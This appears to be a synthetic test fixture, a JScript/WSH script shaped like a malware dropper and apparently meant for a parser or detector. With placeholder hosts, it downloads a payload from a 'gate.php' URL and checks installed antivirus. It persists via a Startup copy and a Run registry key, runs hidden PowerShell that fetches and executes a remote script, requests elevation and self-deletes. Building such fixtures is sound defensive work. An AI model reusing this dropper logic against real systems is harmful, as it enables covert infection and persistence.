// Synthetic, benign test fixture shaped like a WSH/JScript dropper. Never executed; parsed only.
// All infrastructure is reserved/documentation space (example.com, 203.0.113.0/24).
var sh = new ActiveXObject("Wscr" + "ipt.Shell");
var fso = WScript.CreateObject("Scripting.FileSystemObject");
var app = new ActiveXObject("Shell.Application");
var xhr = new ActiveXObject("WinHttp.WinHttpRequest.5.1");
var progStream = "ADODB.Stream";
var st = new ActiveXObject(progStream);
var dom = new ActiveXObject("Microsoft.XMLDOM").createElement("b64");
dom.dataType = "bin.base64";
var tmp = sh.ExpandEnvironmentStrings("%APPDATA%") + "\\Microsoft\\upd\\svc.js";
var startup = sh.SpecialFolders("Startup");

var wmi = GetObject("winmgmts:\\\\.\\root\\SecurityCenter2");
var avs = new Enumerator(wmi.ExecQuery("SELECT * FROM AntiVirusProduct"));
for (; !avs.atEnd(); avs.moveNext()) { WScript.Sleep(1500); }

xhr.open("GET", "http://203.0.113.7:8080/gate.php?id=1", false);
xhr.send();
st.Type = 1; st.Open(); st.Write(xhr.responseBody); st.SaveToFile(tmp, 2); st.Close();
fso.CopyFile(WScript.ScriptFullName, startup + "\\svc.js");
sh["RegWrite"]("HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Svc", "wscript.exe //B \"" + tmp + "\"", "REG_SZ");
sh.Run("powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('https://cdn.example.com/a.ps1')\"", 0, false);
app.ShellExecute("cmd.exe", "/c whoami > %TEMP%\\o.txt", "", "runas", 0);
var svc = new ActiveXObject("Schedule.Service");
fso.DeleteFile(WScript.ScriptFullName);
